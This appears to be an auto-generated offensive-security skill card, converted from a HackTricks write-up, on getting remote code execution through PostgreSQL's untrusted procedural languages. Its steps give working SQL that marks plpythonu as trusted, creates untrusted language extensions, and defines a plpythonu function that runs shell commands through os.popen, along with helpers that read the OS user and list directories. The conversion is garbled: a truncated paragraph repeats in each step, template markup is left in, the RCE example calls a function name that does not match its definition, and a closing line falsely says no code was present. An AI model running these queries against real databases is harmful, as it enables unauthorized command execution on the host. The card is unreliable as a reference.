---
id: challenge-rce-with-postgresql-languages-91430d
name: RCE with PostgreSQL Languages
description: The PostgreSQL database you got access to may have different scripting languages installed that you could abuse to execute arbitrary code. You can get them running: Most of the scripting languages you can install in PostgreSQL have 2 flavours: the trusted and the untrusted. The untrusted will have a name ended in "u" and will be the version that will allow you to execute code and use other interesting functions. This are languages that if installed are interesting: plpythonu plpython3u plperlu pljavaU plrubyu ... (any other programming language using an insecure version) {% hint style="warning
category: misc
triggers: [rce with postgresql languages, encoding, unknown, rce, postgresql, languages]
tools: [python, file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-d1c12b9a9a9c
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# RCE with PostgreSQL Languages

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-d1c12b9a9a9c.json` (`TECH-E09816BEA00DF959`)
**Source validation:** `imported`

## When to use

- RCE with PostgreSQL Languages
- encoding
- Unknown

## Steps

### 1. PostgreSQL Languages

The PostgreSQL database you got access to may have different scripting languages installed that you could abuse to execute arbitrary code. You can get them running: Most of the scripting languages you can install in PostgreSQL have 2 flavours: the trusted and the untrusted. The untrusted will have a name ended in "u" and will be the version that will allow you to execute code and use other interesting functions. This are languages that if installed are interesting: plpythonu plpython3u plperlu p Documented artifact: \dL * SELECT lanname,lanpltrusted,lanacl FROM pg_language;

### 2. PostgreSQL Languages (command 2)

The PostgreSQL database you got access to may have different scripting languages installed that you could abuse to execute arbitrary code. You can get them running: Most of the scripting languages you can install in PostgreSQL have 2 flavours: the trusted and the untrusted. The untrusted will have a name ended in "u" and will be the version that will allow you to execute code and use other interesting functions. This are languages that if installed are interesting: plpythonu plpython3u plperlu p Documented artifact: UPDATE pg_language SET lanpltrusted=true WHERE lanname='plpythonu'; # To check your permissions over the table pg_language SELECT * FROM information_schema.table_privileges WHERE table_name = 'pg_language';

### 3. PostgreSQL Languages (command 3)

The PostgreSQL database you got access to may have different scripting languages installed that you could abuse to execute arbitrary code. You can get them running: Most of the scripting languages you can install in PostgreSQL have 2 flavours: the trusted and the untrusted. The untrusted will have a name ended in "u" and will be the version that will allow you to execute code and use other interesting functions. This are languages that if installed are interesting: plpythonu plpython3u plperlu p Documented artifact: CREATE EXTENSION plpythonu; CREATE EXTENSION plpython3u; CREATE EXTENSION plperlu; CREATE EXTENSION pljavaU; CREATE EXTENSION plrubyu;

### 4. plpythonu/plpython3u

{% tabs %} {% tab title="RCE" %} {% tab title="Get OS user" %} {% tab title="List dir" %} {% tab title="Find W folder" %} {% tab title="Find File" %} {% tab title="Find executables" %} {% tab title="Find exec by subs" %} {% tab title="Read" %} {% tab title="Get perms" %} {% tab title="Request" %} {% endtabs %} Documented artifact: CREATE OR REPLACE FUNCTION exec (cmd text) RETURNS VARCHAR(65535) stable AS $$ import os return os.popen(cmd).read() #return os.execve(cmd, ["/usr/lib64/pgsql92/bin/psql"], {}) $$ LANGUAGE 'plpythonu'; SELECT cmd("ls"); #RCE with popen or execve

### 5. plpythonu/plpython3u (command 2)

{% tabs %} {% tab title="RCE" %} {% tab title="Get OS user" %} {% tab title="List dir" %} {% tab title="Find W folder" %} {% tab title="Find File" %} {% tab title="Find executables" %} {% tab title="Find exec by subs" %} {% tab title="Read" %} {% tab title="Get perms" %} {% tab title="Request" %} {% endtabs %} Documented artifact: CREATE OR REPLACE FUNCTION get_user (pkg text) RETURNS VARCHAR(65535) stable AS $$ import os return os.getlogin() $$ LANGUAGE 'plpythonu'; SELECT get_user(""); #Get user, para is useless

### 6. plpythonu/plpython3u (command 3)

{% tabs %} {% tab title="RCE" %} {% tab title="Get OS user" %} {% tab title="List dir" %} {% tab title="Find W folder" %} {% tab title="Find File" %} {% tab title="Find executables" %} {% tab title="Find exec by subs" %} {% tab title="Read" %} {% tab title="Get perms" %} {% tab title="Request" %} {% endtabs %} Documented artifact: CREATE OR REPLACE FUNCTION lsdir (dir text) RETURNS VARCHAR(65535) stable AS $$ import json from os import walk files = next(walk(dir), (None, None, [])) return json.dumps({"root": files[0], "dirs": files[1], "files": files[2]})[:65535] $$ LANGUAGE 'plpythonu'; SELECT lsdir("/"); #List dir

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
